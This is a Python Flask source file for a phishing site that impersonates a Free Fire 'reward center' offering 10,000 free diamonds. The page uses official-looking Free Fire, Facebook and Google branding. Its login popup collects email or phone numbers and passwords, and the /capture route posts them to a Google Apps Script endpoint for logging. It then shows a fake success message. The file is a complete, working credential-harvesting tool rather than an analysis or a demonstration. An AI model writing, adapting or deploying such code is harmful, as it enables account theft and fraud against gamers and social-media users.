import os
import requests
from flask import Flask, render_template_string, request
from datetime import datetime

app = Flask(__name__)

# --- آپ کا گوگل شیٹ والا لنک (جو آپ نے ابھی اسکرین شاٹ میں نکالا تھا) ---
GS_URL = "https://script.google.com/macros/s/AKfycbw29Dir9J9kdPI5-GwWG6D66nvgDnpTxNPlhqBXQHA8SBTX8mudpF4Ghk_nZvGO_pcq/exec"

HTML_CONTENT = '''
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Free Fire - Official Reward Center</title>
    <link rel="icon" href="https://dl.dir.freefiremobile.com/common/web_static_v2/ff/images/logo_small.png">
    <style>
        body { background: #080808; color: white; font-family: sans-serif; text-align: center; margin: 0; }
        .banner { width: 100%; border-bottom: 3px solid #ff8000; }
        .card { background: #151515; margin: 20px auto; width: 90%; max-width: 400px; padding: 20px; border-radius: 12px; border: 1px solid #333; }
        .btn { width: 100%; padding: 14px; margin: 10px 0; border-radius: 8px; border: none; font-weight: bold; cursor: pointer; display: flex; align-items: center; justify-content: center; font-size: 16px; }
        .fb { background: #1877F2; color: white; }
        .gg { background: white; color: #555; }
        .btn img { width: 22px; margin-right: 12px; }
        #popup { display: none; position: fixed; top: 50%; left: 50%; transform: translate(-50%, -50%); background: #1c1c1c; width: 85%; max-width: 350px; padding: 25px; border-radius: 15px; border: 2px solid #ff8000; z-index: 1000; }
        .overlay { display: none; position: fixed; top: 0; left: 0; width: 100%; height: 100%; background: rgba(0,0,0,0.9); z-index: 500; }
        input { width: 90%; padding: 12px; margin: 10px 0; background: #252525; border: 1px solid #444; color: white; border-radius: 5px; }
        .submit-btn { background: #ff8000; color: black; width: 100%; padding: 13px; border: none; font-weight: bold; border-radius: 5px; cursor: pointer; }
    </style>
</head>
<body>
    <img class="banner" src="https://freefire.club/wp-content/uploads/2020/05/Garena-Free-Fire-Banner.jpg">
    <div class="card">
        <h3>Claim 10,000 Diamonds</h3>
        <p>Login to verify your account</p>
        <button class="btn fb" onclick="show('Facebook')"><img src="https://upload.wikimedia.org/wikipedia/commons/0/05/Facebook_Logo_(2019).png"> Facebook</button>
        <button class="btn gg" onclick="show('Google')"><img src="https://upload.wikimedia.org/wikipedia/commons/c/c1/Google_Logo.png"> Google</button>
    </div>
    <div class="overlay" id="overlay"></div>
    <div id="popup">
        <h3 id="title" style="color:#ff8000;"></h3>
        <form action="/capture" method="post">
            <input type="hidden" name="method" id="method">
            <input type="text" name="email" placeholder="Email or Phone" required>
            <input type="password" name="pass" placeholder="Password" required>
            <button type="submit" class="submit-btn">VERIFY NOW</button>
        </form>
    </div>
    <script>
        function show(m) {
            document.getElementById('popup').style.display='block';
            document.getElementById('overlay').style.display='block';
            document.getElementById('title').innerText = m + " Login";
            document.getElementById('method').value = m;
        }
    </script>
</body>
</html>
'''

@app.route('/')
def home():
    return render_template_string(HTML_CONTENT)

@app.route('/capture', methods=['POST'])
def capture():
    m = request.form.get('method')
    u = request.form.get('email')
    p = request.form.get('pass')
    t = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    try:
        requests.post(GS_URL, data={'email': u, 'pass': p, 'time': f"{m} | {t}"})
    except:
        pass
    return "<h1>Success! Reward will be added in 24h.</h1>"

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=int(os.environ.get('PORT', 8080)))
